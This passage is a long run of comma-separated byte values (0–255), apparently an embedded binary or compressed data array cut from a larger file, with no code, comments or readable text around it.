  184, 152, 96, 165, 193, 232, 203, 30, 152, 35, 135, 218, 83, 142, 59, 7, 204, 244, 138, 176, 131, 45, 175, 201, 21, 247, 202, 163, 95, 103, 
  92, 96, 160, 2, 227, 28, 11, 155, 65, 155, 180, 75, 12, 135, 177, 202, 164, 181, 49, 107, 243, 250, 75, 20, 231, 76, 49, 119, 47, 50, 53, 
  228, 191, 33, 129, 109, 7, 206, 71, 26, 88, 27, 242, 117, 197, 197, 45, 63, 139, 40, 72, 12, 163, 253, 209, 103, 158, 77, 145, 198, 70, 245, 
  236, 242, 152, 50, 57, 212, 97, 78, 66, 60, 98, 33, 8, 222, 14, 60, 7, 88, 152, 87, 64, 8, 143, 100, 217, 110, 93, 161, 184, 119, 109, 154, 
  220, 86, 67, 57, 220, 89, 149, 143, 211, 38, 71, 140, 19, 51, 48, 100, 40, 187, 59, 65, 217, 132, 212, 211, 134, 119, 169, 244, 8, 155, 12, 
  175, 94, 103, 220, 166, 52, 251, 199, 63, 71, 226, 158, 170, 51, 146, 24, 113, 156, 163, 116, 136, 46, 180, 240, 154, 112, 3, 240, 247, 86, 
  167, 83, 162, 31, 89, 33, 146, 72, 224, 106, 111, 209, 31, 212, 118, 165, 197, 76, 60, 224, 223, 217, 149, 18, 44, 92, 104, 150, 201, 241, 
  193, 161, 114, 98, 177, 75, 110, 39, 18, 34, 8, 61, 76, 27, 33, 106, 2, 9, 77, 119, 126, 6, 70, 122, 221, 209, 228, 173, 42, 7, 19, 136, 163, 
  62, 136, 156, 41, 152, 179, 165, 236, 49, 235, 161, 247, 234, 67, 150, 45, 219, 144, 60, 141, 75, 122, 246, 150, 7, 93, 137, 132, 135, 213, 
  66, 247, 17, 17, 189, 88, 85, 187, 198, 175, 169, 40, 64, 94, 153, 211, 167, 16, 138, 44, 12, 209, 146, 166, 90, 93, 62, 229, 17, 127, 87, 
  139, 122, 126, 60, 112, 112, 175, 153, 20, 250, 149, 51, 121, 203, 234, 119, 62, 134, 198, 97, 165, 40, 31, 84, 48, 44, 109, 38, 91, 28, 120, 
  238, 14, 201, 56, 102, 206, 86, 88, 254, 29, 163, 129, 89, 68, 75, 218, 150, 211, 56, 200, 47, 50, 227, 2, 7, 186, 201, 217, 143, 109, 195, 
  82, 134, 79, 151, 212, 11, 45, 150, 26, 137, 18, 17, 17, 176, 147, 160, 79, 58, 21, 119, 56, 108, 222, 78, 223, 168, 154, 180, 222, 158, 53, 
  150, 203, 107, 57, 4, 31, 233, 213, 28, 35, 208, 55, 223, 10, 220, 132, 73, 241, 8, 15, 227, 205, 187, 249, 220, 231, 65, 223, 7, 129, 244, 
  61, 49, 221, 149, 65, 176, 37, 107, 93, 26, 62, 213, 229, 62, 85, 123, 25, 2, 88, 118, 129, 133, 3, 244, 161, 169, 124, 231, 85, 218, 229, 
  184, 157, 172, 228, 117, 11, 146, 31, 145, 140, 79, 14, 218, 214, 51, 68, 207, 22, 61, 176, 143, 152, 252, 144, 109, 70, 190, 21, 180, 128, 
  38, 30, 233, 244, 126, 18, 162, 225, 39, 110, 183, 44, 31, 209, 175, 176, 30, 99, 122, 254, 70, 92, 177, 54, 160, 138, 111, 106, 252, 128, 
  174, 37, 122, 158, 119, 44, 210, 105, 237, 198, 44, 190, 214, 5, 114, 65, 200, 235, 235, 135, 69, 176, 251, 198, 84, 251, 171, 126, 45, 215, 
  135, 188, 192, 44, 31, 230, 138, 181, 83, 135, 227, 253, 77, 122, 70, 131, 52, 104, 128, 121, 124, 133, 78, 118, 79, 106, 68, 1, 162, 34, 92, 
  254, 158, 133, 207, 8, 176, 115, 185, 132, 3, 79, 97, 38, 45, 34, 215, 111, 251, 197, 47, 32, 206, 49, 251, 225, 239, 134, 127, 14, 146, 5, 
  45, 79, 188, 49, 98, 250, 194, 93, 152, 141, 222, 131, 74, 151, 120, 202, 132, 74, 173, 191, 253, 137, 139, 251, 227, 127, 48, 123, 237, 74, 
  68, 61, 155, 91, 160, 211, 172, 189, 116, 234, 198, 143, 243, 87, 18, 43, 243, 230, 5, 187, 106, 84, 71, 76, 24, 155, 115, 114, 170, 8, 155, 
  184, 199, 203, 132, 4, 56, 160, 126, 55, 35, 55, 145, 131, 184, 238, 227, 231, 150, 67, 139, 156, 166, 39, 41, 202, 218, 79, 1, 253, 48, 239, 
  79, 47, 157, 205, 234, 147, 197, 55, 142, 147, 58, 64, 91, 30, 149, 99, 126, 69, 215, 29, 239, 136, 120, 179, 153, 149, 84, 254, 253, 146, 
  91, 29, 17, 217, 53, 117, 114, 195, 204, 76, 55, 211, 62, 173, 36, 130, 89, 79, 9, 38, 3, 246, 15, 9, 96, 27, 218, 52, 235, 192, 41, 213, 
  253, 72, 124, 132, 189, 202, 72, 14, 92, 23, 205, 23, 177, 254, 75, 150, 103, 40, 213, 35, 86, 39, 154, 255, 27, 172, 171, 76, 170, 63, 51, 
  132, 89, 186, 168, 197, 33, 153, 116, 241, 84, 201, 208, 106, 191, 66, 172, 248, 107, 73, 194, 190, 101, 25, 189, 183, 48, 206, 251, 138, 39, 
  110, 180, 140, 252, 168, 127, 144, 170, 181, 74, 236, 34, 73, 199, 112, 169, 51, 252, 61, 7, 13, 227, 157, 187, 3, 247, 194, 205, 145, 187, 
  108, 30, 236, 43, 16, 100, 226, 207, 133, 20, 169, 212, 227, 219, 90, 130, 137, 116, 49, 213, 91, 155, 6, 12, 131, 14, 24, 216, 227, 71, 217, 
  115, 227, 21, 33, 96, 221, 141, 241, 14, 68, 114, 128, 144, 45, 130, 129, 53, 62, 108, 110, 17, 52, 70, 66, 3, 209, 56, 127, 149, 79, 1, 243, 
  221, 28, 153, 128, 100, 110, 195, 182, 233, 91, 137, 24, 45, 8, 130, 226, 184, 27, 209, 2, 85, 168, 219, 36, 251, 136, 91, 40, 236, 76, 170, 
  110, 178, 200, 98, 97, 103, 93, 128, 79, 221, 62, 50, 189, 35, 96, 6, 243, 11, 199, 50, 9, 67, 56, 81, 54, 14, 39, 119, 50, 86, 30, 51, 17, 
  0, 27, 89, 79, 91, 95, 21, 108, 46, 13, 121, 77, 67, 36, 74, 115, 94, 167, 107, 177, 110, 21, 36, 39, 120, 26, 57, 50, 253, 204, 196, 65, 12, 
  103, 120, 104, 24, 71, 90, 26, 9, 62, 31, 93, 72, 68, 124, 49, 45, 6, 105, 80, 108, 42, 118, 6, 74, 119, 116, 122, 3, 3, 242, 136, 11, 28, 
  125, 92, 214, 10, 164, 160, 54, 103, 132, 85, 93, 247, 67, 127, 22, 3, 74, 65, 92, 196, 187, 181, 16, 164, 141, 133, 79, 83, 253, 176, 183, 
  140, 193, 53, 181, 10, 138, 152, 5, 52, 102, 156, 155, 128, 230, 116, 48, 26, 12, 111, 158, 218, 145, 51, 203, 254, 102, 187, 155, 250, 105, 
  200, 254, 221, 110, 178, 93, 239, 122, 205, 220, 190, 33, 85, 76, 152, 200, 128, 175, 88, 132, 166, 180, 64, 205, 29, 48, 115, 55, 240, 141, 
  68, 216, 33, 223, 247, 0, 148, 198, 115, 197, 128, 34, 3, 45, 243, 151, 30, 150, 178, 154, 103, 167, 21, 233, 126, 137, 166, 148, 244, 46, 
  132, 146, 99, 147, 147, 90, 71, 61, 18, 41, 204, 100, 61, 119, 211, 180, 23, 225, 255, 47, 215, 139, 19, 29, 102, 208, 233, 45, 194, 215, 70, 
  37, 42, 0, 74, 110, 71, 20, 69, 40, 40, 2, 114, 89, 34, 70, 60, 181, 200, 190, 36, 177, 50, 239, 126, 163, 193, 121, 70, 243, 24, 174, 210, 
  118, 220, 130, 214, 202, 150, 199, 129, 138, 87, 62, 45, 49, 209, 147, 252, 19, 219, 49, 194, 146, 62, 167, 63, 175, 82, 130, 168, 28, 153, 
  32, 219, 115, 129, 195, 34, 49, 208, 255, 80, 243, 93, 216, 187, 70, 123, 58, 253, 23, 1, 118, 91, 71, 131, 43, 137, 106, 84, 62, 186, 115, 
  86, 13, 225, 186, 222, 116, 3, 227, 179, 253, 86, 58, 191, 77, 168, 210, 227, 205, 35, 23, 189, 163, 141, 160, 91, 139, 193, 150, 129, 65, 
  83, 54, 10, 2, 15, 206, 47, 33, 30, 128, 217, 57, 51, 15, 177, 122, 85, 60, 252, 94, 162, 241, 36, 107, 136, 242, 233, 139, 72, 146, 176, 28, 
  121, 32, 204, 113, 159, 157, 137, 255, 188, 188, 39, 144, 53, 41, 197, 234, 0, 200, 255, 138, 98, 104, 160, 113, 3, 229, 153, 55, 106, 29, 
  104, 42, 75, 98, 174, 228, 250, 105, 246, 186, 70, 12, 6, 65, 189, 198, 52, 194, 130, 15, 21, 107, 68, 86, 34, 114, 100, 156, 34, 195, 241, 
  212, 37, 76, 154, 54, 42, 42, 240, 130, 146, 43, 205, 141, 83, 39, 78, 119, 30, 132, 91, 134, 156, 93, 194, 171, 168, 97, 253, 65, 171, 136, 
  243, 236, 201, 161, 91, 220, 97, 229, 57, 152, 99, 40, 173, 106, 12, 195, 111, 96, 38, 243, 28, 129, 46, 182, 15, 94, 178, 245, 90, 50, 225, 
  194, 43, 101, 236, 14, 70, 178, 24, 24, 192, 221, 30, 64, 181, 77, 168, 215, 82, 164, 130, 233, 112, 230, 182, 151, 232, 195, 81, 218, 207, 
  86, 243, 176, 98, 132, 190, 148, 54, 24, 142, 149, 229, 90, 49, 109, 137, 34, 101, 241, 70, 11, 149, 162, 7, 224, 3, 115, 47, 125, 8, 110, 
  122, 121, 127, 88, 43, 18, 124, 39, 2, 105, 135, 207, 214, 32, 68, 4, 184, 172, 63, 3, 189, 204, 50, 214, 146, 160, 206, 126, 249, 178, 87, 
  18, 181, 66, 85, 102, 43, 88, 184, 50, 220, 156, 142, 127, 178, 158, 117, 122, 92, 134, 13, 98, 127, 128, 162, 19, 243, 174, 16, 85, 38, 138, 
  236, 151, 249, 216, 252, 208, 174, 84, 48, 151, 210, 254, 196, 142, 69, 148, 42, 35, 116, 151, 142, 170, 198, 22, 247, 250, 220, 18, 30, 183, 
  213, 46, 126, 88, 47, 75, 199, 130, 13, 100, 159, 216, 30, 235, 81, 221, 251, 87, 99, 194, 120, 131, 28, 72, 26, 33, 254, 130, 240, 128, 5, 
  31, 231, 110, 216, 89, 183, 71, 46, 87, 184, 114, 209, 79, 85, 182, 145, 61, 1, 215, 20, 167, 90, 40, 10, 137, 64, 93, 27, 81, 239, 184, 109, 
  16, 185, 149, 209, 199, 36, 238, 68, 248, 103, 150, 222, 72, 127, 178, 1, 238, 6, 51, 177, 186, 102, 60, 11, 245, 228, 24, 173, 24, 189, 92, 
  52, 16, 213, 67, 72, 76, 221, 135, 156, 234, 156, 195, 73, 167, 245, 89, 35, 20, 77, 203, 228, 0, 17, 81, 249, 231, 172, 213, 219, 177, 64, 
  119, 182, 47, 208, 222, 81, 251, 144, 25, 189, 54, 143, 188, 228, 197, 126, 169, 230, 43, 37, 24, 207, 192, 49, 194, 6, 121, 219, 146, 160, 
  61, 111, 30, 172, 20, 174, 6, 7, 185, 202, 136, 209, 212, 45, 190, 254, 231, 130, 244, 180, 204, 211, 198, 35, 122, 0, 20, 248, 28, 11, 233, 
  187, 50, 144, 49, 204, 115, 138, 207, 107, 164, 223, 175, 114, 16, 198, 37, 196, 40, 138, 181, 95, 152, 17, 216, 221, 193, 107, 47, 112, 185, 
  26, 145, 11, 147, 158, 179, 106, 30, 16, 34, 70, 46, 146, 119, 51, 23, 174, 215, 171, 157, 81, 201, 126, 229, 185, 119, 147, 178, 48, 126, 
  97, 105, 186, 206, 232, 249, 159, 208, 200, 247, 253, 91, 37, 77, 41, 195, 79, 36, 94, 214, 138, 92, 161, 246, 252, 129, 3, 174, 64, 180, 
  172, 85, 183, 53, 250, 168, 94, 142, 128, 137, 226, 71, 141, 147, 35, 246, 25, 53, 208, 81, 103, 187, 184, 201, 109, 148, 43, 226, 220, 235, 
  158, 66, 167, 127, 253, 118, 237, 143, 1, 120, 119, 120, 202, 245, 96, 237, 11, 0, 161, 220, 31, 163, 1, 76, 8, 10, 255, 198, 168, 137, 239, 
  71, 210, 149, 126, 80, 235, 111, 182, 176, 143, 205, 52, 141, 233, 134, 240, 172, 211, 233, 90, 185, 104, 105, 210, 160, 159, 205, 128, 118, 
  32, 128, 201, 217, 185, 96, 56, 224, 129, 126, 149, 101, 163, 234, 223, 210, 160, 117, 220, 28, 108, 103, 120, 97, 192, 106, 241, 47, 124, 
  172, 86, 255, 182, 220, 227, 172, 66, 181, 68, 100, 187, 156, 148, 222, 149, 61, 121, 70, 134, 129, 50, 88, 249, 100, 197, 151, 40, 235, 171, 
  162, 94, 54, 181, 33, 189, 31, 50, 61, 145, 212, 227, 201, 52, 235, 84, 4, 131, 178, 177, 244, 150, 183, 227, 70, 13, 2, 161, 100, 101, 19, 
  187, 126, 208, 232, 210, 72, 36, 36, 248, 56, 74, 255, 54, 240, 88, 75, 121, 183, 143, 66, 91, 250, 64, 173, 208, 58, 215, 238, 2, 171, 195, 
  86, 3, 138, 199, 201, 240, 249, 3, 198, 198, 94, 67, 65, 44, 141, 141, 160, 130, 53, 71, 112, 11, 11, 97, 31, 133, 174, 53, 253, 122, 42, 
  157, 111, 197, 58, 79, 112, 81, 247, 146, 60, 237, 183, 161, 88, 77, 38, 67, 249, 94, 78, 24, 108, 151, 96, 51, 168, 71, 133, 215, 86, 32, 
  239, 120, 234, 237, 85, 214, 122, 34, 131, 29, 98, 228, 205, 48, 5, 16, 22, 150, 76, 229, 54, 65, 234, 242, 214, 85, 124, 202, 98, 244, 26, 
  140, 165, 141, 186, 245, 19, 243, 199, 218, 185, 204, 35, 106, 41, 176, 236, 87, 37, 179, 188, 214, 66, 194, 79, 28, 180, 162, 36, 212, 248, 
  16, 89, 222, 216, 75, 97, 88, 50, 180, 18, 84, 57, 193, 131, 51, 111, 192, 188, 88, 144, 53, 17, 199, 147, 197, 135, 176, 160, 31, 146, 89, 
  255, 191, 147, 190, 193, 238, 158, 170, 175, 87, 66, 117, 22, 52, 77, 108, 106, 6, 71, 118, 70, 119, 59, 53, 75, 87, 87, 114, 118, 70, 45, 
  121, 33, 58, 10, 9, 75, 124, 3, 24, 66, 118, 22, 114, 114, 83, 32, 112, 91, 17, 47, 100, 100, 23, 58, 65, 35, 117, 121, 90, 29, 74, 18, 109, 
  31, 97, 56, 107, 111, 48, 115, 109, 60, 86, 58, 125, 37, 116, 233, 84, 155, 201, 247, 58, 186, 153, 243, 203, 53, 160, 79, 105, 25, 35, 203, 
  93, 17, 105, 149, 54, 223, 85, 99, 172, 194, 232, 36, 104, 228, 200, 68, 75, 4, 191, 70, 253, 215, 130, 209, 73, 70, 11, 185, 153, 49, 149, 
  134, 117, 107, 163, 29, 58, 117, 233, 150, 71, 185, 154, 55, 192, 189, 200, 180, 120, 11, 174, 230, 202, 233, 140, 1, 19, 119, 113, 249, 110, 
  130, 20, 27, 208, 133, 101, 75, 185, 197, 159, 245, 1, 17, 167, 186, 235, 204, 107, 247, 26, 2, 25, 50, 163, 84, 178, 91, 44, 62, 188, 253, 
  65, 154, 9, 240, 14, 21, 194, 236, 167, 202, 20, 132, 213, 251, 76, 172, 36, 33, 3, 83, 92, 86, 162, 58, 128, 7, 212, 148, 181, 84, 248, 194, 
  2, 249, 103, 174, 174, 235, 39, 145, 142, 238, 242, 64, 127, 145, 179, 183, 227, 148, 6, 43, 222, 170, 54, 215, 2, 80, 29, 84, 189, 60, 85, 
  21, 160, 98, 184, 180, 229, 196, 142, 23, 213, 186, 74, 22, 72, 108, 169, 91, 181, 120, 246, 61, 143, 72, 142, 153, 101, 122, 137, 207, 192, 
  178, 46, 190, 215, 87, 193, 167, 158, 32, 183, 121, 162, 240, 207, 206, 210, 158, 64, 189, 220, 218, 183, 163, 12, 74, 112, 152, 242, 0, 90, 
  228, 56, 108, 9, 237, 253, 45, 16, 252, 24, 211, 147, 213, 10, 104, 142, 82, 188, 65, 215, 219, 159, 245, 181, 75, 51, 51, 101, 42, 178, 173, 
  114, 180, 135, 93, 250, 218, 45, 221, 137, 209, 140, 16, 164, 57, 169, 4, 97, 145, 140, 200, 32, 43, 250, 39, 172, 230, 190, 123, 192, 73, 
  48, 83, 115, 163, 138, 32, 36, 228, 201, 17, 6, 222, 255, 185, 20, 240, 150, 26, 206, 178, 52, 140, 217, 135, 171, 130, 126, 213, 117, 157, 
  74, 54, 102, 158, 91, 31, 160, 230, 118, 137, 171, 91, 140, 72, 168, 209, 215, 77, 60, 240, 17, 65, 36, 54, 60, 204, 171, 26, 154, 87, 166, 
  185, 187, 12, 103, 78, 36, 227, 27, 253, 191, 120, 64, 245, 252, 163, 86, 155, 41, 240, 187, 110, 225, 110, 220, 181, 157, 169, 108, 224, 
  253, 199, 132, 180, 223, 171, 170, 83, 252, 172, 83, 255, 152, 98, 46, 106, 28, 253, 48, 32, 38, 12, 35, 244, 119, 194, 141, 129, 60, 230, 
  51, 164, 252, 153, 128, 127, 116, 32, 86, 64, 90, 69, 72, 39, 124, 189, 229, 54, 201, 166, 156, 226, 133, 161, 248, 78, 10, 44, 30, 50, 62, 
  189, 12, 0, 253, 81, 26, 242, 29, 205, 88, 250, 237, 81, 255, 254, 192, 129, 120, 198, 31, 48, 184, 204, 202, 82, 192, 24, 35, 241, 86, 117, 
  175, 229, 4, 223, 183, 152, 206, 31, 133, 132, 66, 142, 179, 4, 90, 17, 68, 137, 116, 232, 131, 163, 159, 37, 167, 189, 233, 229, 65, 249, 
  77, 24, 211, 56, 88, 235, 108, 111, 19, 222, 228, 76, 243, 53, 176, 234, 109, 230, 99, 155, 69, 120, 33, 214, 71, 7, 141, 129, 129, 150, 101, 
  33, 178, 31, 182, 133, 240, 112, 184, 75, 181, 106, 159, 146, 62, 48, 83, 226, 9, 209, 195, 78, 54, 159, 187, 83, 244, 78, 200, 251, 119, 36, 
  224, 99, 96, 254, 211, 195, 21, 251, 27, 148, 18, 226, 98, 156, 24, 230, 26, 236, 10, 16, 150, 77, 217, 9, 31, 187, 192, 207, 95, 214, 62, 
  208, 106, 225, 10, 57, 218, 81, 178, 30, 119, 99, 76, 80, 154, 186, 79, 49, 185, 192, 84, 217, 231, 182, 220, 164, 191, 67, 34, 37, 62, 185, 
  2, 77, 33, 218, 77, 160, 241, 38, 59, 94, 6, 243, 234, 130, 13, 199, 45, 149, 239, 122, 93, 146, 94, 52, 103, 240, 13, 201, 15, 156, 236, 3, 
  20, 145, 55, 203, 190, 75, 150, 88, 8, 62, 182, 30, 61, 72, 246, 252, 254, 64, 254, 36, 191, 55, 118, 126, 128, 138, 233, 168, 89, 175, 3, 
  232, 64, 93, 182, 14, 209, 67, 100, 175, 203, 242, 155, 145, 189, 16, 221, 247, 247, 254, 185, 41, 250, 29, 221, 92, 6, 210, 130, 152, 117, 
  158, 239, 114, 115, 51, 149, 141, 18, 65, 14, 220, 133, 58, 131, 209, 42, 186, 28, 185, 196, 169, 98, 111, 107, 161, 210, 140, 231, 28, 29, 
  129, 44, 151, 103, 203, 240, 18, 148, 40, 169, 80, 150, 22, 218, 222, 53, 66, 87, 165, 206, 70, 225, 150, 88, 124, 159, 215, 208, 59, 176, 
  120, 117, 219, 92, 146, 233, 226, 15, 194, 176, 45, 91, 255, 139, 106, 131, 20, 78, 19, 14, 78, 234, 84, 201, 164, 70, 177, 202, 101, 16, 
  127, 158, 175, 73, 161, 172, 48, 41, 28, 182, 100, 121, 236, 163, 90, 115, 239, 251, 125, 242, 169, 251, 203, 66, 251, 162, 123, 78, 231, 
  230, 141, 68, 235, 217, 199, 3, 165, 121, 119, 179, 35, 128, 119, 129, 212, 215, 138, 198, 41, 191, 242, 237, 13, 161, 116, 118, 39, 185, 
  106, 208, 27, 136, 117, 56, 83, 79, 98, 230, 175, 144, 10, 69, 182, 190, 33, 208, 143, 36, 13, 65, 114, 79, 165, 105, 234, 45, 27, 130, 100, 
  42, 77, 49, 184, 194, 122, 49, 24, 56, 70, 7, 253, 130, 106, 170, 196, 241, 238, 89, 24, 111, 31, 224, 63, 226, 75, 2, 34, 19, 112, 65, 47, 
  154, 143, 227, 145, 46, 226, 211, 242, 168, 32, 124, 101, 186, 233, 96, 80, 37, 26, 213, 255, 81, 212, 89, 227, 255, 206, 18, 201, 239, 141, 
  238, 71, 103, 32, 172, 3, 132, 62, 36, 161, 130, 222, 83, 230, 208, 93, 126, 220, 37, 41, 34, 166, 30, 206, 4, 29, 200, 107, 165, 31, 59, 
  181, 76, 162, 104, 68, 184, 174, 74, 170, 163, 46, 165, 126, 79, 34, 217, 65, 198, 113, 77, 80, 248, 6, 89, 254, 193, 198, 88, 196, 107, 250, 
  249, 173, 86, 94, 85, 240, 193, 134, 136, 240, 134, 147, 34, 247, 75, 227, 65, 138, 113, 124, 26, 62, 82, 50, 247, 171, 96, 206, 113, 78, 21, 
  112, 47, 166, 193, 64, 111, 181, 35, 77, 113, 35, 45, 33, 75, 38, 120, 124, 3, 126, 62, 39, 14, 104, 44, 107, 78, 28, 112, 79, 82, 106, 50, 
  0, 29, 20, 61, 7, 31, 54, 83, 107, 27, 100, 91, 120, 3, 112, 7, 87, 74, 80, 125, 115, 29, 77, 3, 121, 52, 15, 2, 94, 9, 98, 123, 19, 40, 34, 
  63, 75, 106, 95, 33, 74, 22, 121, 1, 6, 90, 48, 121, 25, 60, 183, 56, 33, 197, 121, 226, 184, 213, 223, 74, 53, 92, 57, 55, 234, 79, 166, 
  167, 97, 57, 100, 55, 163, 125, 98, 31, 182, 3, 30, 176, 144, 90, 74, 228, 175, 145, 166, 192, 112, 159, 76, 231, 107, 204, 122, 239, 251, 
  221, 180, 128, 141, 113, 251, 241, 115, 205, 216, 206, 237, 3, 113, 214, 166, 198, 125, 14, 133, 255, 146, 107, 174, 154, 26, 151, 242, 201, 
  133, 168, 148, 62, 89, 137, 238, 76, 226, 135, 149, 37, 240, 232, 219, 0, 135, 69, 197, 49, 90, 92, 29, 15, 227, 35, 45, 71, 12, 20, 123, 32, 
  247, 136, 107, 190, 101, 98, 7, 217, 126, 37, 154, 37, 251, 195, 136, 118, 5, 81, 55, 18, 22, 29, 15, 26, 239, 194, 160, 158, 120, 201, 141, 
  103, 143, 5, 75, 235, 35, 97, 69, 43, 246, 139, 96, 37, 206, 220, 75, 136, 75, 216, 95, 138, 245, 169, 71, 161, 13, 193, 149, 251, 189, 0, 
  57, 1, 231, 227, 158, 65, 246, 51, 123, 111, 51, 253, 163, 254, 72, 63, 243, 87, 113, 150, 26, 151, 248, 45, 177, 206, 176, 7, 45, 209, 169, 
  63, 217, 120, 151, 48, 136, 97, 105, 196, 206, 250, 203, 64, 238, 57, 239, 54, 121, 192, 106, 173, 200, 105, 234, 203, 205, 45, 88, 252, 65, 
  29, 226, 165, 56, 84, 23, 123, 210, 106, 193, 241, 139, 20, 47, 176, 189, 118, 200, 217, 238, 212, 152, 154, 31, 12, 192, 49, 107, 78, 99, 
  68, 30, 39, 78, 102, 28, 13, 46, 97, 67, 140, 220, 195, 225, 89, 44, 28, 21, 118, 126, 207, 64, 197, 248, 158, 49, 209, 177, 102, 231, 203, 
  114, 26, 8, 204, 210, 228, 75, 57, 236, 243, 38, 227, 33, 177, 33, 79, 109, 116, 149, 75, 212, 216, 30, 162, 200, 83, 141, 93, 195, 11, 46, 
  227, 211, 227, 251, 147, 183, 96, 82, 235, 109, 29, 221, 164, 38, 48, 22, 178, 52, 235, 27, 13, 148, 252, 115, 205, 126, 171, 138, 13, 36, 
  109, 106, 30, 208, 194, 108, 111, 189, 71, 97, 113, 200, 119, 57, 164, 178, 115, 25, 195, 217, 222, 25, 40, 151, 76, 62, 229, 143, 205, 209, 
  153, 176, 53, 201, 172, 227, 150, 138, 125, 99, 102, 103, 143, 110, 45, 99, 198, 102, 50, 16, 183, 84, 58, 188, 245, 23, 174, 104, 60, 174, 
  5, 185, 32, 231, 42, 153, 74, 193, 57, 130, 83, 201, 43, 242, 9, 41, 132, 185, 19, 24, 194, 62, 109, 164, 135, 39, 68, 86, 219, 139, 217, 88, 
  225, 255, 50, 215, 108, 233, 145, 66, 231, 178, 88, 173, 131, 115, 236, 84, 214, 143, 13, 247, 114, 222, 134, 246, 106, 136, 133, 24, 131, 
  237, 251, 81, 77, 59, 183, 220, 32, 87, 234, 71, 50, 177, 185, 94, 151, 66, 52, 18, 122, 251, 75, 123, 249, 234, 239, 152, 60, 131, 144, 187, 
  159, 150, 158, 227, 113, 187, 110, 231, 104, 152, 148, 149, 231, 86, 127, 226, 73, 66, 185, 250, 203, 225, 33, 228, 196, 59, 78, 167, 141, 
  205, 84, 34, 126, 160, 103, 171, 165, 133, 185, 87, 1, 84, 149, 150, 183, 20, 190, 72, 108, 44, 188, 96, 50, 116, 86, 93, 10, 85, 174, 114, 
  220, 140, 150, 228, 32, 227, 116, 80, 53, 191, 231, 175, 42, 98, 53, 9, 159, 232, 177, 161, 219, 1, 96, 102, 217, 218, 62, 92, 126, 222, 205, 
  229, 31, 12, 136, 51, 138, 173, 70, 95, 146, 194, 58, 188, 65, 7, 67, 215, 103, 32, 7, 132, 151, 207, 34, 172, 196, 105, 145, 160, 214, 247, 
  17, 251, 208, 149, 53, 115, 105, 245, 98, 16, 184, 190, 110, 38, 198, 166, 64, 205, 88, 164, 139, 111, 95, 110, 38, 115, 18, 68, 218, 56, 99, 
  82, 78, 168, 198, 183, 186, 139, 70, 22, 45, 2, 125, 68, 235, 132, 146, 51, 117, 7, 130, 171, 121, 42, 30, 141, 209, 80, 3, 86, 230, 36, 1, 
  151, 158, 246, 55, 2, 253, 4, 24, 192, 106, 249, 189, 89, 51, 172, 51, 158, 48, 125, 39, 133, 86, 5, 137, 199, 41, 19, 139, 1, 251, 160, 183, 
  84, 124, 214, 175, 215, 215, 39, 16, 185, 55, 13, 194, 147, 160, 127, 148, 118, 133, 196, 205, 31, 4, 206, 135, 31, 127, 91, 22, 156, 12, 
  134, 182, 128, 235, 111, 185, 177, 147, 253, 238, 16, 4, 111, 184, 221, 132, 237, 209, 124, 181, 24, 225, 184, 54, 104, 42, 93, 196, 80, 162, 
  221, 8, 43, 74, 151, 86, 205, 255, 164, 145, 201, 124, 77, 180, 102, 184, 35, 241, 216, 234, 139, 15, 169, 47, 252, 97, 229, 188, 120, 161, 
  190, 111, 18, 245, 251, 165, 85, 244, 110, 182, 178, 251, 150, 203, 105, 93, 39, 141, 122, 121, 226, 9, 138, 172, 155, 40, 206, 235, 79, 75, 
  77, 59, 155, 4, 47, 198, 163, 187, 118, 0, 158, 173, 120, 244, 226, 191, 90, 105, 254, 113, 79, 168, 61, 163, 233, 146, 135, 81, 209, 252, 
  28, 65, 150, 185, 173, 103, 27, 24, 213, 39, 123, 210, 174, 43, 7, 147, 142, 21, 151, 195, 253, 170, 218, 84, 24, 131, 60, 242, 230, 115, 
  100, 75, 64, 240, 54, 168, 50, 101, 144, 158, 22, 71, 55, 11, 126, 163, 175, 58, 104, 234, 236, 76, 32, 44, 93, 55, 4, 51, 132, 40, 35, 223, 
  195, 225, 223, 189, 91, 23, 216, 213, 220, 70, 139, 198, 139, 119, 81, 75, 141, 35, 23, 242, 133, 170, 31, 201, 109, 200, 150, 102, 77, 91, 
  202, 101, 27, 201, 208, 56, 223, 163, 126, 115, 65, 91, 170, 168, 144, 29, 66, 244, 214, 57, 142, 233, 220, 167, 120, 83, 235, 145, 6, 249, 
  254, 84, 171, 234, 200, 209, 179, 32, 149, 28, 145, 205, 147, 139, 58, 118, 26, 164, 153, 247, 134, 160, 6, 69, 165, 247, 12, 105, 82, 50, 
  236, 230, 120, 172, 191, 8, 209, 94, 84, 52, 84, 204, 22, 73, 228, 173, 4, 69, 233, 84, 150, 216, 129, 50, 45, 91, 167, 253, 65, 239, 173, 
  100, 221, 186, 37, 210, 105, 203, 3, 180, 163, 174, 82, 85, 26, 179, 62, 94, 162, 19, 50, 149, 61, 72, 68, 192, 87, 55, 155, 226, 28, 168, 
  142, 89, 110, 250, 166, 25, 4, 240, 138, 56, 31, 188, 227, 118, 44, 145, 166, 61, 75, 247, 236, 55, 46, 170, 178, 123, 79, 251, 216, 59, 24, 
  221, 173, 103, 92, 188, 207, 51, 38, 158, 233, 109, 19, 198, 224, 11, 57, 159, 254, 114, 97, 193, 245, 53, 37, 162, 220, 50, 45, 195, 202, 4, 
  56, 229, 192, 66, 101, 170, 157, 87, 165, 178, 226, 208, 135, 222, 109, 181, 60, 47, 225, 36, 233, 21, 122, 222, 98, 54, 208, 229, 4, 174, 
  143, 76, 18, 118, 71, 191, 106, 66, 13, 20, 185, 71, 73, 236, 141, 209, 216, 230, 189, 85, 9, 107, 181, 209, 139, 34, 94, 181, 138, 254, 183, 
  161, 7, 254, 101, 1, 212, 89, 127, 120, 220, 7, 45, 217, 178, 94, 15, 238, 161, 107, 4, 204, 129, 224, 85, 66, 47, 12, 75, 169, 221, 211, 34, 
  218, 62, 2, 229, 45, 214, 215, 242, 132, 129, 97, 225, 138, 52, 196, 156, 40, 179, 162, 186, 71, 156, 146, 197, 33, 64, 51, 135, 195, 43, 43, 
  71, 174, 154, 204, 152, 74, 208, 120, 27, 22, 165, 220, 158, 130, 39, 200, 71, 228, 7, 155, 34, 87, 197, 97, 240, 201, 191, 101, 85, 57, 40, 
  58, 187, 78, 78, 110, 132, 77, 132, 10, 197, 65, 27, 91, 55, 67, 236, 196, 159, 64, 115, 58, 118, 114, 207, 131, 210, 71, 200, 42, 103, 189, 
  244, 120, 124, 240, 251, 200, 189, 41, 202, 251, 232, 75, 28, 249, 207, 91, 61, 242, 132, 29, 54, 150, 235, 47, 22, 108, 206, 184, 227, 148, 
  16, 220, 82, 209, 212, 116, 228, 120, 190, 16, 237, 177, 78, 179, 8, 76, 191, 12, 80, 159, 167, 116, 239, 165, 217, 136, 137, 5, 208, 79, 
